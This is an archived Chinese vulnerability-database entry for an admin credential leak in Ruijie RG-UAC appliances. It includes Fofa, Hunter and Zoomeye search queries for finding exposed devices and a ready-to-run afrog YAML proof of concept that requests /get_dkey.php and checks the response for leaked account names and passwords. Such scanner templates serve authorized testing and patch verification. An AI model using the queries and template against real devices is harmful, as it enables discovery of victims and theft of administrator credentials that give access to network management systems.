---
title: 'ruijie-rg-uac-account-password-leakage: 锐捷RG-UAC存在管理账号密码泄露'
cve: ''
severity: 中危
type: ''
vendor: 锐捷
product: 锐捷RG UAC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-rg-uac-account-password-leakage.yaml
biupoc_url: https://poc.biu.life/ti/RJUJV-A39ycAjYCXyOLVFLfgZpt_YsIAQbGc3P7TLqYIjTaK7JOWdI2TBnu_ae6FOnCspdizl0Z3vfImaOl5qJ7n85K1zS7CO9X2rt26CGX4tDifYu1yOs_u7tJriJeTqEbCnlrxaxzZBZ2J9g
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-RG-UAC-%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2-CNVD-2021-14536.md
- https://www.cnblogs.com/sec-wuyy/p/14504460.html
- https://blog.aabyss.cn/post-117.html
- https://www.ruijie.com.cn/gy/xw-aqtg/84232
- https://www.ruijie.com.cn/gy/xw-aqtg-zw/86924
- https://axingde.github.io/2021/04/05/%E9%94%90%E6%8D%B7RG-UAC%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2021-14536/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-14536.yaml
- https://www.cnblogs.com/gloves7/p/17613158.html
- https://blog.csdn.net/qq_44877321/article/details/129024235
- https://cn-sec.com/archives/2155980.html
---

# ruijie-rg-uac-account-password-leakage: 锐捷RG-UAC存在管理账号密码泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RJUJV-A39ycAjYCXyOLVFLfgZpt_YsIAQbGc3P7TLqYIjTaK7JOWdI2TBnu_ae6FOnCspdizl0Z3vfImaOl5qJ7n85K1zS7CO9X2rt26CGX4tDifYu1yOs_u7tJriJeTqEbCnlrxaxzZBZ2J9g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：锐捷RG UAC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷RG-UAC统一上网行为管理审计系统存在账号密码信息泄露,可以间接获取用户账号密码信息登录后台。Fofa: title="RG-UAC登录页面" && body="admin" || app="Ruijie-RG-UAC" || title="rg-uac"Hunter: app.name="Ruijie 锐捷 RG-UAC"Zoomeye: app:"锐捷RG-UAC统一上网行为管理审计系统"

## PoC

```yaml
id: ruijie-rg-uac-account-password-leakage

info:
  name: 锐捷RG-UAC存在管理账号密码泄露
  author: Y3y1ng
  severity: MEDIUM
  verified: true
  description: |-
    锐捷RG-UAC统一上网行为管理审计系统存在账号密码信息泄露,可以间接获取用户账号密码信息登录后台。
    Fofa: title="RG-UAC登录页面" && body="admin" || app="Ruijie-RG-UAC" || title="rg-uac"
    Hunter: app.name="Ruijie 锐捷 RG-UAC"
    Zoomeye: app:"锐捷RG-UAC统一上网行为管理审计系统"
  reference:
    - https://mp.weixin.qq.com/s/rsDCydIJd1gNvXBFKdWeHw
  tags: ruijie,password,leakage
  created: 2023/12/10

rules:
  r0:
    request:
      method: GET
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'get_dkey_passwd(user)') &&
      response.body.bcontains(b'"name":') &&
      response.body.bcontains(b'"password":')
  r1:
    request:
      method: GET
      path: /get_dkey.php
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'get_dkey_passwd(user)') &&
      response.body.bcontains(b'"name":') &&
      response.body.bcontains(b'"password":')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_ruijie-rg-uac-account-password-leakage-锐捷rg-uac存在管理账号密码泄露.yaml`](../../pocs/2025/2025_ruijie-rg-uac-account-password-leakage-锐捷rg-uac存在管理账号密码泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-rg-uac-account-password-leakage.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-RG-UAC-%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2-CNVD-2021-14536.md
- https://www.cnblogs.com/sec-wuyy/p/14504460.html
- https://blog.aabyss.cn/post-117.html
- https://www.ruijie.com.cn/gy/xw-aqtg/84232
- https://www.ruijie.com.cn/gy/xw-aqtg-zw/86924
- https://axingde.github.io/2021/04/05/%E9%94%90%E6%8D%B7RG-UAC%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2021-14536/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-14536.yaml
- https://www.cnblogs.com/gloves7/p/17613158.html
- https://blog.csdn.net/qq_44877321/article/details/129024235
- https://cn-sec.com/archives/2155980.html
